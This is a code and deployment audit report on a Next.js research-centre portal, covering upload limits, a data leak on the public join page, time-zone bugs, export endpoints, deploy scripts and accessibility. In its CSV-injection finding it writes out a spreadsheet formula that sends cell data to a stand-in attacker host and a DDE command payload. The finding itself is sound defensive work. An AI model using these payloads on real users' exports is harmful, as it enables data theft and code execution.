# 08 — UI, performance, deployment, docs and graph audit

**Repository:** `D:\M.Tech\CQST_Portal` · **Branch:** `feature/cqst-standalone` · **Frozen commit:** `8eff7b9`
**Scope:** every `src/app/**/page.tsx`, `layout.tsx` and error/loading state; all `src/components/**`; all
`src/lib/**`; `src/app/api/export/**`; `src/server/actions/exports.ts`; `src/server/reports/**`;
`next.config.ts`, `tsconfig.json`, eslint/prettier/vitest config, `package.json`, `.github/workflows/ci.yml`;
`deploy/**`, `Dockerfile`, `docs/DEPLOYMENT.md`, `docs/DOCS_INDEX.md`; `graphify-out/GRAPH_REPORT.md`.
**Method:** read end to end, then adversarial passes for the specific failure classes named in the brief
(hydration, time zone, server/client boundary, double submit, error states, a11y, N+1, caching, bundle,
exports, CI, deploy, dead code). Every finding below was reproduced by reading the code path; nothing is
inferred from naming convention alone. Counts: 87 pages, 16 route handlers, 136 component files (96 with
`'use client'`), 33 action modules, 30 unit-test files, 0 component tests, 0 E2E.

**Severity scale**
`S1` blocks a core workflow for most real users · `S2` wrong data, data exposure, or a broken deploy ·
`S3` visible defect or operational/performance hazard · `S4` polish, dead code, latent risk.

---

## S1 — Blockers

### 1. Server Actions reject every real upload: the body limit is 1 MB, not 10 MB

`next.config.ts:74-76` sets `experimental.optimizePackageImports` and nothing else. Next 16 keeps the
Server Action body limit at **1 MB** by default and it must be raised under
`experimental.serverActions.bodySizeLimit` (verified in `node_modules/next/dist/docs/app/api-reference/config/next-config-js/serverActions.md`
and in the runtime check in `next/dist/server/app-render/action-handler.js`, which throws `ApiError(413)`
while streaming a multipart body).

Both upload surfaces send the file *inside* a Server Action call:

- `src/components/onboarding/onboarding-form.tsx:314-321` — `FormData` with `photo` (and `idCard`) passed
  to `submitOnboardingAction(formData)`.
- `src/server/actions/onboarding.ts:58-59` — the action is written for `PHOTO_MAX_BYTES = 2 MB`,
  `ID_MAX_BYTES = 10 MB`.
- `src/components/leave/request-form.tsx:104,445` — `MAX_DOCUMENT_BYTES = 10 MB`, document appended to
  `FormData` → `submitLeaveRequest`.
- `src/server/actions/leave.ts:59` — same 10 MB budget.

**Failure path.** A phone photo is 2–6 MB. The request is cut off at 1 MB before the action runs, so no
validation, no audit row, no draft. The onboarding form only catches and prints
`'The application could not be submitted. Check your connection and try again.'`
(`onboarding-form.tsx:327-328`), which sends the applicant to retry the same file forever. `join` is the
only account-creation path, so this blocks onboarding for essentially every applicant with a camera photo;
on `/leave/new` it blocks medical/casual leave, which require a document.

**Fix.** `experimental: { serverActions: { bodySizeLimit: '12mb' } }`, and reduce the client caps to what
the server accepts (`photo ≤ 2 MB` is the stated policy — enforce it in the form and say so in the hint).
Better: move both uploads to a `POST /api/upload` route handler with a streaming/multipart parser so the
limit is explicit and errors are typed, not a 413 before code runs. Add a test that posts a 2.5 MB file.

---

## S2 — High

### 2. The public `/join` page hands the service-role client to unauthenticated visitors

`src/app/join/page.tsx:44-113` builds `createAdminClient()` on a page that the proxy deliberately does not
protect (`src/proxy.ts:27` excludes `join`). With that key it reads and then serialises into the client
component:

- every active `cqst` professor's `full_name` and `group_id` (`:55-77`, `:91-95`, handed to
  `OnboardingForm` at `:143`);
- every research group id + name + advisor id (`:78-81`, `:97-101`);
- every project `code`, `title` and `agency` for the centre (`:82-88`, `:103-109`).

`/directory` is RLS-protected and `/projects` is `ACADEMIC_STAFF`-only, so this page leaks to the open
network exactly what those rules withhold, and each anonymous request costs four service-role queries
(`dynamic = 'force-dynamic'`, no cache, no rate limit — `:14`).

**Failure path.** `curl http://172.18.72.31:3000/join` → the RSC payload contains the full faculty list and
project register. Nothing in the page needs the data at render time except the guide/PI pickers.

**Fix.** Serve the pickers from a rate-limited route handler that returns only `id` + display name, or
require a signed invitation token on `/join` before any lookup. Never ship `agency`/`pi_id` to the browser.

### 3. Three incompatible date conventions; "now" is rendered in the server's time zone

The codebase contains a correct IST layer (`src/components/calendar/format.ts`, `src/components/bookings/format.ts`,
`src/components/events/format.ts`, `toInstant` in `src/server/actions/events.ts:114-129`) — and then three
other conventions that disagree with it. No `TZ` is set anywhere in `deploy/**`, the systemd unit
(`deploy/switch-to-systemd.sh:16-33`) or the Dockerfile, so the process runs in the host's zone (UTC on the
target server).

| Convention | Sites | Result on a UTC server |
|---|---|---|
| Server-local, unpinned | `dashboard/page.tsx:44-49` (greeting), `:51-63` (`day`/`time` for events), `:175` (header date); `chat/page.tsx:230`; `resources/page.tsx:139-140`; `bugs/page.tsx:20`; `admin/bugs/page.tsx:35`; `components/admin/format.ts:12,22` (audit log, platform console, admin users) | 5:30 h wrong; the greeting is wrong for the whole evening and the date rolls over at 05:30 IST |
| Explicitly pinned to `UTC` | `components/leave/copy.ts:128-169` (`formatMoment`, used for every "Submitted" line), `components/claims/format.ts:3-17`, `components/requests/format.ts:3-17` | Same 5:30 h error, but silently "correct-looking" |
| Correct IST | calendar, bookings, events, meetings, `notification-list.tsx:30-37` | — |

The same record therefore shows **"Submitted 18 Dec 09:00"** on `/leave` (UTC) and **"14:30"** on the
dashboard (host-local) — both wrong, in different directions if the host is ever set to IST.
`src/app/(app)/dashboard/page.tsx:353-354` additionally re-parses a formatted string
(`day(...).split(' ')[0]`) to build the date chip, so any locale change breaks the layout silently.

Two related UTC date bugs on the same theme:

- `src/server/auth/session.ts:95` computes `today` with `toISOString().slice(0,10)` for live **seats**
  (`:124-125`, `:207-210`) while the same function uses `todayIST()` for student access (`:200`). For
  5.5 h a day the seat window is evaluated on a different day from every other rule in the app.
- `src/lib/org.ts:70` `todayIso()` does the same for `org_memberships` coverage (`:73-74`).

**Fix.** One helper module (`istDateKey`, `istMoment`, `istNow`) and a lint rule banning
`toLocale*String(` without `timeZone`. Pin `TZ=Asia/Kolkata` in the systemd unit and in
`docker-compose.yml` as belt-and-braces, then delete the `timeZone: 'UTC'` pinning — it is not a policy,
it is a bug that happens to look deliberate.

### 4. `datetime-local` is parsed in the server's zone for tasks, resources and compute

The booking/meeting/event paths convert the wall-clock string to an instant before sending
(`isoFromLocalInput`, `src/components/meetings/format.ts:13`, `src/components/bookings/format.ts:111-120`;
events append `+05:30` in `src/server/actions/events.ts:118-122`). Three features do not:

- `src/components/tasks/kanban-board.tsx:102` sends `dueAt` raw → `src/server/actions/tasks.ts:72`
  `new Date(parsed.data.dueAt).toISOString()`.
- `src/components/resources/resources-client.tsx:187-188` → `src/server/actions/resources.ts:135-136`.
- `src/components/compute/compute-client.tsx:277-281` → `src/server/actions/compute.ts:148`.

**Failure path.** A professor sets a task due `2026-12-18T09:00`. On a UTC server it is stored as
`09:00Z` and renders as **14:30 IST** on the calendar (`src/components/calendar/mapping.ts:192`,
`istTime`), and the reminder email (`tasks.ts:127`) says 14:30. A resource slot booked 09:00–10:00 IST
becomes 14:30–15:30. Because compute scheduling drives a real `pueue` dispatch, a "09:00" scheduled job
runs at 14:30.

**Fix.** Replace all three with the existing `+05:30` parse used by events. Add a unit test that
`'2026-12-18T09:00'` maps to `2026-12-18T03:30:00.000Z`.

### 5. Export builders are public Server Actions — unvalidated, un-MFA'd, and truncating at 5 000 rows

`src/server/actions/exports.ts:1` is a `'use server'` module and `buildLeaveExport` (`:128`) /
`buildClaimsExport` (`:302`) are exported async functions, so Next registers them as callable action
endpoints. The route handlers do the Zod range validation and the AAL2 check
(`api/export/leave/route.ts:197-266`, `api/export/claims/route.ts:158-213`); the actions re-check identity
and role (`exports.ts:134-143`, `:305-314`) but **not** the shape of `range` and **not** `mfaRequired`.

**Failure path.** Any `office`/`chair`/`super_admin` session at AAL1 POSTs `Next-Action: <buildLeaveExport>`
with `{ from: '1900-01-01', to: '2100-01-01' }` and receives up to 5 000 full leave rows (names, roll
numbers, guides, reasons are not in the payload but the register is) as JSON, bypassing the route's
`from <= to` / ISO / quarter validation and the AAL2 gate the route enforces. `buildLeaveExport` uses
`createAdminClient()` (`:145`), so RLS is not a backstop.

Separately, all three exports silently truncate: `.limit(5000)` at `exports.ts:156`, `:326`,
`api/export/onboarding/route.ts:198`, and the workbook's "Total (N records)" row (`api/export/leave/route.ts:101-107`)
implies completeness. A register that exceeds 5 000 rows produces a wrong total with no warning.

Also `currentQuarter()` uses `getUTCMonth()` (`api/export/leave/route.ts:180-186`,
`api/export/claims/route.ts:141-147`), so a default export run on 1 Apr between 00:00 and 05:30 IST
returns Q1, not Q2.

**Fix.** Move the two builders to `src/server/reports/export-data.ts` (no `'use server'`), keep only the
routes as the entry point, validate with the same Zod schema in the action, add the AAL2 check, replace
`.limit(5000)` with keyset pagination or an explicit 422 when the count exceeds the cap, and compute the
quarter in IST.

### 6. CSV export is vulnerable to formula injection

`src/app/(app)/admin/users/export/route.ts:18-20` quotes only when the cell contains `" , \r \n`; it never
defuses a leading `=`, `+`, `-` or `@`. `account.fullName` is user-controlled (a person edits their own
name in `/profile`; `insert onboarding` also sets it).

**Failure path.** A member sets their full name to
`=HYPERLINK("http://attacker.example/?x="&A2,"Open")`, the office exports accounts, opens the `.csv` in
Excel, and every row leaks (or a `=cmd|'/c calc'!A0` DDE payload runs on older Office). The SpreadsheetML
exports are **not** affected — they emit `ss:Type="String"` (`api/export/leave/route.ts:66`), which Excel
does not evaluate (verified; do not "fix" those).

**Fix.** Prefix `'` when `/^[=+\-@\t\r]/` matches, then quote; or emit `\t`-prefixed text. Add a unit test
with a hostile name.

### 7. A healthy deploy is reported as failed when mail is unconfigured

`src/app/api/health/route.ts:18-25` treats missing mail credentials as a failed check, and `:55-66` returns
**503** when any check is false. `deploy/deploy-safe.sh:48-59` runs `curl -fsS http://127.0.0.1:3000/api/health`
in a 30×2 s loop and `exit 1` on failure — after it has already stopped and restarted the service.

**Failure path.** First deploy (or any deploy before `GMAIL_APP_PASSWORD` is filled in) builds fine, starts
fine, serves fine, and the script declares "health check failed", prints the unit status and exits 1. The
operator now believes the release failed; the Dockerfile `HEALTHCHECK` (`Dockerfile:41-42`) marks the
container unhealthy for the same reason.

**Fix.** Split liveness (`/api/health` → 200 if the process serves, DB reachable) from readiness
(`/api/health?full=1` with the secret → per-subsystem map). The deploy gate must use liveness.

### 8. The mail dispatcher runs as an account that cannot read its own secret, and exits 0

`deploy/install-email-timer.sh:15` installs the oneshot as `User=cqst_server`.
`deploy/dispatch-mail.sh:9-16` reads `CRON_SECRET` out of `.env.production`, which
`docs/DEPLOYMENT.md:34,166-167` documents as `root:cqstapp 0640`. `cqst_server` is not in `cqstapp`
(same doc, `:168-169`), so `grep` fails, `SECRET` is empty, and the script prints
`"CRON_SECRET is not set; nothing to do"` and **`exit 0`**.

**Failure path.** `email_outbox` never drains on the documented production layout. Every notification,
approval request and decision mail sits queued; the application has already recorded the event, so nothing
in the UI looks broken. The timer reports success twice a minute forever.

**Fix.** Run the unit as `cqstapp` (or `root` with `ProtectSystem`), fail loudly (`exit 1`) when the file is
unreadable, and add a health check that asserts the outbox has drained within N minutes. Make `set -e` plus
an explicit `[ -r "$ENV_FILE" ]` guard, not `2>/dev/null`.

### 9. `set-cron-secret.sh` can lock the application out of its own environment

`deploy/set-cron-secret.sh:12-13` appends to `.env.production` and then `chmod 600`. The runtime user
`cqstapp` can no longer read it, so `next start` loses every secret on the next restart, while
`deploy/cqst-integrity:46-50` starts reporting `environment file mode: ... 600` as an integrity failure.

**Fix.** `chown root:cqstapp` + `chmod 0640` (exactly what `deploy-safe.sh:39-40` installs), or drop the
`chmod` and let `deploy-safe.sh` own permissions.

### 10. `deploy-safe.sh` deploys into the live tree and has no rollback

`deploy/deploy-safe.sh:17-28`: stop service → `tar xzf "$TARBALL" -C "$APP"` over the existing tree →
`npm ci` → `npm run build` → restart. Consequences:

- **Removed files are never removed.** A deleted page or component stays on disk and is compiled into the
  next build, so "delete a route" is not deployable by this script.
- **No rollback.** Any failure after `systemctl stop` (dependency install, build, health check) leaves the
  portal down; `exit 1` at `:25`/`:28` does not restore the previous `.next` or restart the old build.
  `docs/RUNBOOK.md:16-24` promises promotion of a previous deployment; there is no such mechanism here.

**Fix.** Extract into `$APP.release-<sha>`, build there, swap a `current` symlink, keep N releases, restart,
health-check, and only then prune. On failure, point the symlink back and start.

---

## S3 — Medium

### 11. No `loading.tsx`, no error boundary inside the shell, no `global-error.tsx`

There is exactly one error boundary (`src/app/error.tsx`) and one `not-found.tsx`, both at the root. 87 pages
have no `loading.tsx` (`skeleton.tsx` exists and is imported by nobody). A slow page renders nothing; a page
that throws replaces the entire app shell with a full-viewport error page, so the user loses navigation and
the topbar mid-task. `leave/[ref]` calls `notFound()` (`record/page.tsx:26`) and lands on the root 404 with
"Back to dashboard".

**Fix.** Add `src/app/(app)/loading.tsx` (the existing `Skeleton`), `src/app/(app)/error.tsx` that renders
inside the shell, and route-level `loading.tsx` for `/dashboard`, `/leave`, `/calendar`, `/admin/*`.

### 12. The topbar titles most secondary pages "Dashboard"

`src/components/layout/topbar.tsx:57` falls back to `'Dashboard'` when `navLabelForPath` misses.
`nav-config.ts:226-236` only knows `NAV_SECTIONS` entries, so `/notifications`, `/settings`, `/profile`,
`/install`, `/claims/new`, `/leave/new`, `/leave/[ref]`, `/meetings/[id]`, `/tickets/[id]`,
`/calendar/[slug]`, `/announcements/[id]`, `/projects/[code]`, `/admin/onboarding/[id]` all claim to be the
Dashboard.

**Fix.** Derive the title from the route segment map (`/notifications` → "Notifications") and fall back to
`document.title` semantics rather than a hard-coded string.

### 13. Sidebar marks two links as the current page, and two links share a label

`src/components/layout/sidebar.tsx:61-62` uses a plain prefix test, so on `/admin/users` both
"Administration" (`href: '/admin'`) and "Accounts" get `aria-current="page"`; on `/calendar/academic` both
"Calendar" and "Academic calendar" do. Screen readers announce two current pages.
`nav-config.ts:127` and `:164` also render two different destinations labelled **"Office requests"**
(`/requests` and `/admin/requests`) in the same rail.

**Fix.** Mark active only the longest matching href (the function already exists: `navLabelForPath`), and
rename the admin one ("Request queue").

### 14. The mobile drawer is `aria-modal` without a focus trap

`src/components/layout/mobile-nav.tsx:78-133`: initial focus moves to the close button (`:54`) and Escape
closes, but Tab walks straight out of the dialog into the page behind it, and the backdrop is a `<button>`
inside the tab order (`:80-85`). `RoleEditor` and `ReasonDialog` have the same pattern
(`admin/role-editor.tsx:52-66`, `admin/reason-dialog.tsx:56-70`) and additionally never restore focus to the
trigger.

**Fix.** A shared `<Dialog>` with `inert` on the rest of the document (or `focus-trap`), `aria-modal`, and
focus restoration on close.

### 15. The notification bell polls a Server Action every 60 seconds

`src/components/notifications/notification-bell.tsx:52-90` calls `getUnreadNotificationCount()` — a Server
Action POST — on mount, on every `pathname` change, on every `visibilitychange`, and on a 60 s interval that
keeps firing while the tab is hidden (`:82` has no visibility guard; only the event handler checks `:69`).
The layout already server-renders the correct count (`(app)/layout.tsx:65-68`), so every one of those calls
is a cache-less DB round trip per open tab, per minute.

**Fix.** Only poll while visible, back off when the count is 0, and use a `GET /api/notifications/count`
with `ETag`/`304` instead of an action (actions are POST, never cached, and cannot be coalesced).

### 16. Chat re-renders the whole server tree every 6 seconds

`src/components/chat/auto-refresh.tsx:6-19` calls `router.refresh()` every 6 s while visible. The chat page
itself issues 5 queries per render (`chat/page.tsx:34-51`, `:74-101`, `:109-112`) plus the layout's
session/notification work, so an idle open tab costs ~10 full RSC renders and ~80 queries a minute per user.

**Fix.** Poll a lightweight `GET /api/chat/messages?after=<cursor>` and append; or use Supabase Realtime.
Refresh only when the response says something changed.

### 17. Session resolution costs ~4 auth round trips and ~11 queries per navigation

`getSession()` (`src/server/auth/session.ts:93-294`) performs `auth.getUser()`, then 5 parallel queries,
optionally a service-role profile read, two assignment queries, `listMyOrgs()` + `getActiveOrg()`, and
optionally an audit read. `listMyOrgs` (`src/lib/org.ts:95-106`) and `getActiveOrg` (`:210-226`) each call
`auth.getUser()` **again**. `src/lib/supabase/middleware.ts:107-148` then additionally calls `getUser()`, a
`profiles` read, a possible service-role `profiles` fallback, plus `user_roles`, `mfa.getAuthenticatorLevel()`
and `feature_flags` (`:175-186`) — the same work `getSession` does again seconds later.

`getUser()` is a network call to GoTrue, not a local JWT verify, so a page navigation pays 4 auth calls and
10–14 Postgres round trips before the page's own queries. The App Router prefetches sidebar links, so
hovering the rail multiplies this.

**Fix.** Move the route matrix check to the proxy (it already has roles), drop the duplicate profile/MFA
reads from middleware (or have it set a signed request header the RSC can trust), and have `getSession`
take the user id from middleware. Cache roles/flags per request via `cache()` and remove the second
`getUser()` in `org.ts`.

### 18. Calendar loads 13 queries in parallel plus 1 serial, on every view change

`src/server/queries/calendar.ts:77-148` fetches profile, advised groups, led projects, memberships, **all**
groups (`.limit(200)`, `:86`), events, meetings, rooms, academic items, office requests, tasks, review cycles,
claim cycles; then `:186-189` adds a project-code lookup. Navigations that change only the month re-run all
of it. `month-grid.tsx:55,117` then calls `dayLabel()` (a full `Intl` format) per day cell for aria-labels.

**Fix.** Fetch group/project names only for the ids in the result set, fold the two cycle queries into one
union view, and drop the per-cell `Intl` call (format once per week row).

### 19. List pages truncate silently with no pagination

`.limit()` appears 92 times; `.range()` only in `api/events`, `platform`, `changelog`. Representative:

| Page | Cap | Effect |
|---|---|---|
| `leave/page.tsx:106` | 100 / 200 | filter counts are computed from the capped set, so "Approved 120" is wrong once >200 rows |
| `claims/page.tsx:99` | 100 | `totalPending` is a partial sum presented as the total |
| `chat/page.tsx:44,84` | 50 channels / 100 messages | oldest messages unreachable, no "load earlier" |
| `tasks/page.tsx:21` | 200 | done tasks push live ones out |
| `admin/audit/page.tsx` via `queries/audit.ts:102` | 200 | no cursor, no total |
| `dashboard/page.tsx:104-109` | 5 | the KPI and the sentence ("N requests waiting") are capped at 5 |

**Fix.** Cursor pagination on the list pages, `count: 'exact'` for the derived totals (the pattern already
exists at `bookings/page.tsx:77-102` and `notifications.ts:107`), and label capped counts as "N+".

### 20. `/admin/groups` is guarded as `/projects`

`src/app/(app)/admin/groups/page.tsx` and `.../groups/[id]/page.tsx` call `requirePageAccess('/projects')`.
The two rules happen to list the same roles today (`lib/access.ts:101-102`), so nothing is mis-granted, but
the coupling is invisible: widening `/projects` silently widens `/admin/groups`, and the denial message
points at the wrong path.

**Fix.** Pass the real path; add a unit test asserting each page's guard path equals its route.

### 21. Middleware protects two paths that do not exist

`src/lib/supabase/middleware.ts:36` lists `/conferences` (no route; `src/app/(app)/conferences` does not
exist) and `:234` excludes `api/ics` (no route handler). `src/lib/rbac.ts:202-206` and
`src/lib/access.ts` carry `conferences.*` permissions for the same missing feature. `calendar-links.ts:1-26`
only produces Google Calendar URLs, so there is no subscription feed despite the matcher implying one.

**Fix.** Either build the ICS feed and `/conferences`, or delete the four references so the proxy matcher
describes reality.

### 22. Deleted/obsolete UI is still compiled

Five components are never rendered anywhere in `src` (verified by an exhaustive `<Name` scan):

- `src/components/ui/skeleton.tsx`
- `src/components/ui/kbd.tsx` (leftover of a command palette that was never built)
- `src/components/ui/tooltip.tsx`
- `src/components/ui/separator.tsx`
- `src/components/events/agenda-row.tsx`

`src/app/(app)/approvals/page.tsx:47-53` re-declares `mfaRequired`/`aal` as optional on a type that already
has them, so the "AAL2 required" banner is unreachable (the guard redirects first, `server/auth/guard.ts:29`).
`src/lib/supabase/middleware.ts:232-236` exports a `config` that nothing reads (the proxy owns the matcher).

### 23. `SENTRY_DSN` and `BLOB_READ_WRITE_TOKEN` are configuration theatre

Both are written by `.env.example:68-69` and `deploy/write-env.sh:64-65`; no module reads either (verified by
a repo-wide search — the only hits are those two files). An operator who sets them gets no behaviour change
and no error. `GMAIL_IMAP_HOST`/`PORT` are likewise written but unused (`env.ts` exposes no getter).

### 24. `/install` advertises an APK that is not in the build

`src/app/install/page.tsx:81-89` links `/downloads/CQST_Portal.apk?v=1.1`. `public/downloads/` contains only
`.gitkeep` and a README explaining the file is served but not committed, so on a fresh deploy the primary
call to action on the page is a 404. Nothing checks the asset (there is a `deploy/check-assets.sh`; it is not
wired into `deploy-safe.sh`).

### 25. `next/font/google` makes the production build depend on internet access

`src/app/layout.tsx:3,12-31` fetches IBM Plex at build time. `deploy-safe.sh:28` runs `npm run build` **on
the LAN server**, which the docs describe as having no outbound dependency except Gmail
(`docs/DEPLOYMENT.md:3-4`). A build without `fonts.googleapis.com` fails or loses the `--font-*` variables
and the whole design system falls back. Vendor the `.woff2` files with `next/font/local`.

### 26. Several forms report failures as unattributed text, with no live region

`resources-client.tsx:163-164`, `kanban-board.tsx:127`, `ticket-client.tsx:88` and `chat-client.tsx:192-199`
report failures as plain `<p>` with no `role="alert"` in three of the four. Combined with `router.refresh()`
that silently reverts the form, a failed submit looks like the click did nothing. (`notification-list.tsx:126-130`
does it correctly — use that as the pattern.)

---

## S4 — Low / latent

| # | Site | Issue |
|---|---|---|
| 27 | `components/layout/org-switcher.tsx:51-58` | a failed switch silently does nothing; `result.message` is never rendered |
| 28 | `components/bookings/booking-form.tsx:184-185` | `router.push(...)` immediately followed by `router.refresh()` — two navigations for one submit; refresh targets the old route |
| 29 | `components/leave/request-form.tsx:416-457` | `try { … } finally { }` with no `catch`: a network failure is an unhandled rejection and the user sees only the spinner stopping |
| 30 | `components/leave/request-form.tsx:290-319,911` | the submit button is not disabled while `contextBusy`, so on a proxy applicant the request can be validated against the *caller's* balance before the preview arrives (server re-checks, but the client shows a misleading result) |
| 31 | `components/ui/custom-export-form.tsx:15-23` | `today` is computed during render of a client component; a session that hydrates across midnight shows one date in SSR attributes and another in state |
| 32 | `components/pwa/install-banner.tsx:44-46` | `getServerSnapshot` returns `false`, so the banner pops in after hydration on every page — a guaranteed CLS for users who never dismiss it |
| 33 | `components/bookings/room-day-grid.tsx:138`, `components/calendar/week-grid.tsx:252` | `aria-label` on a plain `<div>` with no role — not exposed to assistive tech |
| 34 | `app/(app)/admin/audit/page.tsx:117-127` | loads every account (`listAccounts`) just to build the actor filter, on every audit view |
| 35 | `app/(app)/admin/page.tsx:20-34` | four `count` queries where one grouped aggregate would do |
| 36 | `app/error.tsx:16-18` | logs the error object to the browser console; `digest` is the only thing a user can quote, and production errors otherwise disappear (no server-side sink) |
| 37 | `app/layout.tsx:34` | `metadataBase` falls back to a hard-coded `http://172.18.72.31:3000`, and the real value is a build-time inlined `NEXT_PUBLIC_APP_URL` — an image/OG URL baked into the build cannot follow a host change |
| 38 | `app/api/cron/dispatch/route.ts:10` | doc comment still says "called by Vercel Cron once a minute" while production uses a systemd timer |

---

## Must-have gaps (absent, not broken)

1. **No component or E2E test at all.** `vitest.config.mts:9-14` is `environment: 'node'` with
   `include: ['tests/unit/**']`; there is no `jsdom`, no testing-library, no Playwright. Every finding in
   §1, §4, §6, §12 and §13 would have been caught by one test each. `AGENTS.md` correctly says E2E is not
   wired — it should now say "and must be".
2. **No bundle budget or measurement.** `next.config.ts` has no `@next/bundle-analyzer`, CI records no size,
   and 96 of 136 components are client components. The onboarding route alone ships a 1 225-line form.
3. **No request-level caching strategy.** No `revalidateTag`/`unstable_cache`/`cacheTag` anywhere; every
   navigation re-queries. Not wrong — but with §17 it is the difference between 4 and 14 round trips.
4. **No export audit trail.** `/api/export/onboarding` returns name, personal email, phone, DOB, gender,
   blood group, emergency contact, residence and SSH key for every application
   (`api/export/onboarding/route.ts:26-81,237-291`) and writes no `audit_log` row. §SECURITY.md-level data
   leaving the system should be recorded.
5. **No 404/500 telemetry.** `error.tsx` exists; nothing reports to the server, so a failing page in
   production is invisible.
6. **No accessibility gate.** `aria-label` appears in 47 files, but there is no axe run in CI and the three
   dialogs have no focus trap (§14).
7. **No rate limiting on public server-rendered routes** (`/join`, `/verify`, `/checkin`). `rate-limit.ts`
   exists under `server/security` but the export, verify and checkin routes do not call it.
8. **No media/attachment UI for chat** despite `chat_messages` supporting text only — a stated WhatsApp
   bridge cannot carry files.

---

## Optimisations, ranked by payoff per hour

1. **Delete the middleware duplicate reads (§17).** Largest single win: every navigation loses ~3 auth
   calls and 3 queries. The proxy already fetches roles; pass `x-user-id`/`x-aal` through on a trusted
   internal header (signed) or do the guard in `getSession` only.
2. **Stop the two polls (§15, §16).** ~11 full page renders/minute/user disappear; server load drops
   proportionally to concurrent chat tabs.
3. **Collapse the calendar query set (§18) and cache the static lookups** (`rooms`, `prof_groups` names)
   with `unstable_cache` keyed by org for 5 minutes.
4. **Fix the Server Action body limit (§1) and the timezone family (§3, §4) in one PR.** Both are
   mechanical, both are user-visible on day one, and both make later perf work meaningful.
5. **Add `loading.tsx` + `useLinkStatus` on nav links.** Perceived latency, not measured latency — the
   cheapest UX gain available.
6. **Name-join instead of two-phase lookups** in `dashboard/page.tsx:146-154`, `leave/[ref]/record/_data.ts:72-94`,
   `bookings/page.tsx:129-136`, `chat/page.tsx:107-114`. Four sequential "ids → names" round trips can be
   one embedded select on the existing views.
7. **`optimizePackageImports` is set only for three packages**; `lucide-react` is imported in ~90 files with
   named imports (already covered), but `date-fns` and `motion` are pulled per-route — audit whether
   `motion` (15.x) is used at all in client components; if not, drop the dependency.

---

## CI and deploy gate gaps

`\.github/workflows/ci.yml` (48 lines) is a good skeleton with real holes:

| Gap | Detail |
|---|---|
| No format check | `prettier` is a dependency and `npm run format` writes; nothing verifies. Drift arrives silently. |
| Warnings do not fail | `npm run lint` without `--max-warnings=0`, which is why five dead components (§22) survive. |
| No RLS deny-case gate | The `rls` job runs the suite, but no assertion ties it to the permission matrix in `PLAN §3.2`; `ROLE_TEST_CHECKLIST.md` exists and lists cases the suite does not cover. |
| No dependency audit | No `npm audit --omit=dev` / `--audit-level=high`. |
| No Docker build | `Dockerfile` is never built in CI; the standalone output and the healthcheck are untested. `deploy/docker-compose.yml` drift (§ below) therefore never shows up. |
| Unpinned actions | `actions/checkout@v4`, `supabase/setup-cli@v1`, `actions/setup-node@v4` — tag, not SHA. |
| No concurrency cancel | Two pushes queue two full builds. |
| No cache for `.next` | `cache: npm` covers deps only; every build is cold. |

**Deploy script gaps, in order of risk:** no rollback (`deploy-safe.sh:17-28`) · extracts over the live tree
(`:20`) · health gate conflates readiness with configuration (§7) · mail timer runs as the wrong user (§8) ·
`set-cron-secret.sh` can break the runtime env (§9) · `deploy/check-assets.sh` is not called, so the missing
APK (§24) ships · `deploy/docker-compose.yml` is documented as "a valid alternative" but has no `depends_on`
from `edge` to `app` and no health gate, and `deploy/write-env.sh:10` writes
`NEXT_PUBLIC_APP_URL=http://172.18.72.31` (port 80, Caddy) while `docs/DEPLOYMENT.md:40` documents port 3000
for the systemd layout — the same build cannot serve both, because `NEXT_PUBLIC_*` is inlined
(`docs/DEPLOYMENT.md:51-52` says so explicitly).

---

## Documentation drift (each item is a concrete contradiction)

| Document | Claim | Reality |
|---|---|---|
| `docs/DEPLOYMENT.md:156-159` | "The application does not yet enforce an AAL2 session." | `lib/supabase/middleware.ts:171-209`, `server/auth/guard.ts:29`, all three export routes enforce AAL2. This is the one sentence a security reviewer will quote. |
| `docs/DEPLOYMENT.md:153` | "Roles: … 6 listed" | 15 roles in `lib/rbac.ts:27-125`, and `AS-BUILT.md:43` lists them correctly. |
| `docs/DEPLOYMENT.md:22` vs `:191-199` | systemd `cqst-portal.service` vs "runs on 3000 under PM2", "nothing listens on port 80" | `deploy/switch-to-systemd.sh` exists and is what `AS-BUILT.md` describes; PM2 is retired. |
| `docs/DEPLOYMENT.md:79-81` vs `:84-86` | "Every migration is idempotent" vs "Do not re-run 0024-0032 … 0025 creates policies without a drop" | Adjacent paragraphs contradict each other. |
| `docs/RUNBOOK.md` (whole document, 9 Vercel references, line 3 "assumes … the Vercel CLI") | Vercel deploy/promote/rollback, Supabase cloud PITR backups | Nothing on Vercel. Deploy is `deploy-safe.sh` + systemd; backups are `cqst-backup`. This is the document an on-call engineer opens first. |
| `docs/AS-BUILT.md:53` | "Audit — No audit viewer UI yet." | `/admin/audit` is a 381-line page, in the sidebar, with filters and chain verification. |
| `docs/AS-BUILT.md:12` | "all 7 roles" | 15 roles (corrected three lines later at `:43`). |
| `deploy/README.md:1-57` vs `:139` | Compose is the first-deployment path | Disclaimed only at the bottom: "As deployed: the live portal uses systemd … not the Docker Compose file below". |
| `proxy.ts:23`, `lib/supabase/middleware.ts:234`, `lib/rbac.ts:202-206` | `/api/ics` and `/conferences` exist | Neither exists. |
| `docs/DOCS_INDEX.md` | "Add a row when you add a document" | `docs/audit/` (this series) is not indexed; `deploy/` scripts are only reachable via `deploy/README.md`, which the index lists but does not enumerate. |
| `.env.example:68-69`, `deploy/write-env.sh:64-65` | `SENTRY_DSN`, `BLOB_READ_WRITE_TOKEN` | No reader (see §23). |

---

## Domain completeness (single-org CQST deployment, weighted by breadth of use)

| Domain | % | What is missing or broken |
|---|---|---|
| Authentication & MFA | 90 | No recovery-code UI; no self-service email change; MFA reset is manual |
| Leave | 92 | §1 blocks documented leave; pro-rata is informational only (`leave/page.tsx:160-165`) |
| Approvals | 85 | Delegation table + helper exist, **no UI** (`docs/AS-BUILT.md:59`); unreachable AAL2 banner (§22) |
| Claims / bills | 85 | Export truncation (§5); UTC-pinned timestamps (§3) |
| Hall booking | 90 | Grid allows clicking an occupied hour (`room-day-grid.tsx:142-154`); server rejects, client does not pre-empt |
| Meetings | 88 | Minutes + RSVP complete; no recording/attachment |
| Calendar | 84 | 14 queries (§18); no ICS feed despite the matcher (§21); `/calendar/[slug]` exists only for events |
| Announcements | 88 | No edit; publish/archive only |
| Tasks / Kanban | 78 | §4 timezone bug on every due date; no drag-and-drop, no pagination |
| Tickets | 80 | Client create + staff actions; no SLA/escalation |
| Resources | 74 | §4 timezone bug; no file-resource upload (URL only) |
| Compute | 74 | §4 timezone bug on `scheduledStart`; presets are hard-coded to one workstation |
| Chat | 68 | 6 s full refresh (§16), 100-message cap, 200-person picker cap (`chat/page.tsx:44-50`), no attachments |
| Onboarding | 86 | §1 blocks the normal photo size; §2 exposes faculty/projects |
